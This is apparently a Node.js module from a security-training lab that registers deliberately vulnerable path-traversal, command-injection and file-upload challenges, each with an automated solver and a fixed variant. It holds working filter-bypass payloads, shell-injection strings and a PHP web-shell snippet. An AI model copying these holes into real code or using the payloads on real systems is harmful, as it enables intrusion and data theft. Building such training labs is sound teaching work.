// Path traversal (30) + command injection (15) + unrestricted file upload (20). Registered into lab-instances.js.
// Real files are read and a real shell is used, inside the locked-down container (read-only root, no capabilities,
// no internet). The upload class decides what the server WOULD do with the file; nothing uploaded is executed.
// INTENTIONALLY VULNERABLE: training use only.
const crypto = require('crypto');
const fs = require('fs');
const path = require('path');
const { execSync, execFileSync } = require('child_process');

const ROOT = process.env.LAB_FILES_DIR || '/app/uploads/labs';

module.exports = function register({ add, cookies, findFlag, rejected }) {
  // Create the instance's files the first time it is used (the verifier loads this module too and must not write).
  const ensure = (d, files) => {
    if (d.ready) return;
    for (const [rel, text] of Object.entries(files)) {
      const p = path.join(ROOT, d.id, rel);
      fs.mkdirSync(path.dirname(p), { recursive: true });
      fs.writeFileSync(p, text);
    }
    d.ready = true;
  };
  const deny = (res, code, msg) => res.status(code || 403).json({ success: false, error: { code: code === 404 ? 'NOT_FOUND' : 'FORBIDDEN', message: msg || 'Forbidden' } });

  // ------------------------------------------------------------ path traversal
  (function traversal() {
    let n = 0;
    const CTX = [['query-file', 'query', 'file'], ['query-name', 'query', 'name'], ['body', 'body', 'file'], ['header', 'header', 'X-File'], ['cookie', 'cookie', 'app_file']];
    const FILT = {
      none:   { desc: 'no filter',                                            read: (v) => v,                                                     pay: () => '../private/credentials.txt' },
      strip1: { desc: '"../" is removed once (not recursively)',              read: (v) => v.replace(/\.\.\//g, ''),                               pay: () => '....//private/credentials.txt' },
      dblenc: { desc: 'a literal "../" is rejected, then the value is URL-decoded again', read: (v) => { if (/\.\.\//.test(v)) return null; try { return decodeURIComponent(v); } catch { return v; } }, pay: () => '%2e%2e%2fprivate%2fcredentials.txt' },
      prefix: { desc: 'the path must start with "public/"',                   read: (v) => (v.startsWith('public/') ? v : null),                    pay: () => 'public/../private/credentials.txt' },
      abs:    { desc: 'any path is accepted and resolved from the base',      read: (v) => v,                                                      pay: (d) => path.join(ROOT, d.id, 'private', 'credentials.txt') },
      bslash: { desc: '"../" is rejected but "..\\" is later normalised to "/"', read: (v) => (/\.\.\//.test(v) ? null : v.replace(/\\/g, '/')),     pay: () => '..\\private\\credentials.txt' },
    };
    for (const filter of Object.keys(FILT)) {
      for (const [cname, where, key] of CTX) {
        n++;
        const id = 'TRV-' + String(n).padStart(3, '0');
        add({
          id, sub: 'Directory/Path Traversal', fix: 'traversal', auth: true, cwe: 'CWE-22', owasp: 'A01:2021', sev: n <= 10 ? 'P2 High' : 'P3 Medium',
          technique: `Path traversal through the ${cname} input; ${FILT[filter].desc}`, title: `File viewer (${cname})`, variant: { cname, filter },
          hint: `A document viewer that reads the file named in ${where === 'query' ? 'the ' + key + ' query parameter' : where === 'body' ? 'the JSON field ' + key : where === 'header' ? 'the ' + key + ' header' : 'the ' + key + ' cookie'}. Documents live in public/.`,
          handle(req, res) {
            ensure(this, { 'public/readme.txt': 'Welcome to the document store.\n', 'private/credentials.txt': this.flag + '\n' });
            let v = where === 'query' ? String(req.query[key] || '') : where === 'body' ? String((req.body || {})[key] || '') : where === 'header' ? String(req.headers[key.toLowerCase()] || '') : String(cookies(req)[key] || '');
            const base = path.join(ROOT, this.id);
            if (this.fixedNow) {
              const full = path.resolve(base, 'public', path.basename(v) || 'readme.txt');
              return full.startsWith(path.join(base, 'public') + path.sep) && fs.existsSync(full) ? res.json({ success: true, data: { content: fs.readFileSync(full, 'utf8') } }) : deny(res, 404, 'No such document');
            }
            v = FILT[filter].read(v);
            if (v === null) return rejected(res, 'Blocked by input filter');
            // the viewer resolves relative names under public/, except the prefix variant which is relative to the lab root
            const full = filter === 'prefix' ? path.resolve(base, v) : path.resolve(base, 'public', v);
            try { return res.json({ success: true, data: { content: fs.readFileSync(full, 'utf8') } }); }
            catch (e) { return deny(res, 404, 'No such document'); }
          },
          async solve(call) {
            const p = FILT[filter].pay(this);
            const base = '/api/v1/svc/' + this.id;
            if (where === 'query') return findFlag(await call('GET', `${base}?${key}=${encodeURIComponent(p)}`));
            if (where === 'body') return findFlag(await call('POST', base, { body: { [key]: p } }));
            if (where === 'header') return findFlag(await call('GET', base, { headers: { [key]: p } }));
            return findFlag(await call('GET', base, { headers: { Cookie: `${key}=${encodeURIComponent(filter === 'dblenc' ? p : p)}` } }));
          },
        });
      }
    }
  })();

  // ------------------------------------------------------------ command injection
  (function cmdi() {
    let n = 0;
    const WRAP = { bare: (q) => `echo hello ${q}`, dq: (q) => `echo "hello ${q}"`, sq: (q) => `echo 'hello ${q}'` };
    const FILT = {
      none:    { desc: 'no filter',                          run: (q) => q },
      nosemi:  { desc: 'semicolons are stripped',            run: (q) => q.replace(/;/g, '') },
      nospace: { desc: 'spaces are stripped',                run: (q) => q.replace(/ /g, '') },
      nocat:   { desc: 'the word cat is blocked',            run: (q) => (/cat/.test(q) ? null : q) },
      nopipe:  { desc: '; | & are stripped',                 run: (q) => q.replace(/[;|&]/g, '') },
    };
    const payload = (ctx, filter, file) => {
      const q = ctx === 'dq' ? '"' : ctx === 'sq' ? "'" : '';
      const sep = { none: ';', nosemi: ' && ', nospace: ';', nocat: ';', nopipe: '\n' }[filter];
      const sp = filter === 'nospace' ? '' : ' ';
      const cmd = filter === 'nospace' ? `cat\${IFS}${file}` : filter === 'nocat' ? `tac ${file}` : `cat ${file}`;
      return ctx === 'bare' ? `x${sep}${cmd}` : `x${q}${sep}${cmd}${sep}echo${sp}${q}`;
    };
    for (const filter of Object.keys(FILT)) {
      for (const ctx of Object.keys(WRAP)) {
        n++;
        const id = 'CMD-' + String(n).padStart(3, '0');
        add({
          id, sub: 'Command Injection', fix: 'cmdi', auth: true, cwe: 'CWE-78', owasp: 'A03:2021', sev: n <= 5 ? 'P1 Critical' : 'P2 High',
          technique: `OS command injection where the input lands ${ctx === 'bare' ? 'unquoted' : ctx === 'dq' ? 'inside double quotes' : 'inside single quotes'}; ${FILT[filter].desc}`, title: `Greeting tool (${ctx})`, variant: { ctx, filter },
          hint: 'GET ?name=... runs a shell command to greet you. The flag is in deploy.key next to this lab\'s files.',
          handle(req, res) {
            ensure(this, { 'deploy.key': this.flag + '\n' });
            let q = String(req.query.name || '');
            if (this.fixedNow) return res.json({ success: true, data: { output: execFileSync('echo', ['hello', q], { encoding: 'utf8', timeout: 3000 }) } });
            q = FILT[filter].run(q);
            if (q === null) return rejected(res, 'Blocked by input filter');
            try { return res.json({ success: true, data: { output: execSync(WRAP[ctx](q), { encoding: 'utf8', timeout: 3000, shell: '/bin/sh', cwd: path.join(ROOT, this.id) }) } }); }
            catch (e) { return res.json({ success: false, error: { code: 'EXEC_ERROR', message: String(e.message).slice(0, 200) } }); }
          },
          async solve(call) {
            const file = path.join(ROOT, this.id, 'deploy.key');
            return findFlag(await call('GET', `/api/v1/svc/${this.id}?name=${encodeURIComponent(payload(ctx, filter, file))}`));
          },
        });
      }
    }
  })();

  // ------------------------------------------------------------ unrestricted file upload
  (function upload() {
    let n = 0;
    const EXEC = /\.(php\d?|phtml|pht|jsp|asp|aspx)$/i;           // what the web server would run
    const RENDER = /\.(html?|svg)$/i;                              // what it serves inline from our origin
    const CONF = /^(\.htaccess|web\.config)$/i;                    // per-directory config
    const dangerous = (name) => EXEC.test(name) || RENDER.test(name) || CONF.test(path.basename(name));
    const M = [
      ['blacklist stops only ".php"', ['shell.phtml', 'shell.php5'], (b) => !/\.php$/.test(b.filename), (b) => b.filename],
      ['blacklist is case-sensitive', ['shell.PHP', 'shell.Phtml'], (b) => !/\.(php|phtml)$/.test(b.filename), (b) => b.filename],
      ['double extension: ends in an image extension but the server runs the first one', ['shell.php.jpg', 'shell.jsp.png'], (b) => /\.(jpg|png|gif)$/i.test(b.filename), (b) => (/\.(php|jsp)\./i.test(b.filename) ? b.filename.replace(/\.(jpg|png|gif)$/i, '') : b.filename)],
      ['only the client-sent Content-Type is checked', ['shell.php', 'shell.jsp'], (b) => /^image\//.test(b.contentType), (b) => b.filename],
      ['only the magic bytes are checked', [['shell.php', 'GIF89a<?php system($_GET[0]); ?>'], ['shell.php', '\u0089PNG\r\n<?php system($_GET[0]); ?>']], (b) => /^(GIF89a|\u0089PNG)/.test(b.content), (b) => b.filename],
      ['the filename is used as a path (traversal)', ['../../public/shell.php', '..\\..\\public\\shell.php'], (b) => true, (b) => path.posix.normalize(b.filename.replace(/\\/g, '/'))],
      ['NUL byte truncation after the extension check', ['shell.php\u0000.jpg', 'shell.phtml\u0000.png'], (b) => /\.(jpg|png)$/i.test(b.filename), (b) => b.filename.split('\u0000')[0]],
      ['SVG images are allowed and may contain script', ['logo.svg', 'badge.svg'], (b) => /\.(svg|png|jpg)$/i.test(b.filename), (b) => b.filename],
      ['HTML is allowed and served from the app\'s own origin', ['notes.html', 'report.htm'], (b) => /\.(html?|txt|pdf)$/i.test(b.filename), (b) => b.filename],
      ['per-directory config files are not on the blacklist', ['.htaccess', 'web.config'], (b) => !EXEC.test(b.filename), (b) => b.filename],
    ];
    M.forEach(([why, samples, accepts, finalName], mi) => {
      [0, 1].forEach((v) => {
        n++;
        const id = 'UPL-' + String(n).padStart(3, '0');
        const sample = samples[v];
        const body = () => (Array.isArray(sample) ? { filename: sample[0], contentType: 'application/octet-stream', content: sample[1] } : { filename: sample, contentType: mi === 3 ? 'image/png' : 'application/octet-stream', content: mi === 7 ? '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>' : 'x' });
        add({
          id, sub: 'Unrestricted File Upload', fix: 'traversal', auth: true, cwe: 'CWE-434', owasp: 'A04:2021', sev: mi < 6 ? 'P1 Critical' : 'P2 High',
          technique: `Unrestricted upload: ${why}`, title: `Avatar upload (${why.split(':')[0].slice(0, 40)})`, variant: { why, v },
          hint: 'POST {filename, contentType, content}. The response says where the file is stored and how the web server will treat it. It should only ever be an image.',
          handle(req, res) {
            const b = { filename: String((req.body || {}).filename || ''), contentType: String((req.body || {}).contentType || ''), content: String((req.body || {}).content || '') };
            if (this.fixedNow) {
              const okExt = /^[A-Za-z0-9_-]+\.(jpg|jpeg|png|gif)$/.test(b.filename);
              const okType = /^image\/(jpeg|png|gif)$/.test(b.contentType) && /^(GIF8|\u0089PNG|\xFF\xD8)/.test(b.content);
              return okExt && okType ? res.json({ success: true, data: { stored: crypto.randomBytes(8).toString('hex') + path.extname(b.filename).toLowerCase(), servedAs: 'image' } }) : rejected(res, 'Only JPEG, PNG and GIF images are accepted');
            }
            if (!accepts(b)) return rejected(res, 'This file type is not allowed');
            const stored = finalName(b);
            const kind = EXEC.test(stored) || /\.(php|jsp)\./i.test(stored) ? 'executed by the web server' : RENDER.test(stored) ? 'served inline from the application origin' : CONF.test(path.basename(stored)) ? 'applied as web server configuration' : 'served as a download';
            const bad = dangerous(stored) || /\.\.\//.test(stored) || EXEC.test(stored);
            return bad ? res.json({ success: true, data: { stored: '/uploads/' + stored, willBe: kind, internalRef: this.flag } }) : res.json({ success: true, data: { stored: '/uploads/' + stored, willBe: kind } });
          },
          async solve(call) { return findFlag(await call('POST', `/api/v1/svc/${this.id}`, { body: body() })); },
        });
      });
    });
  })();
};
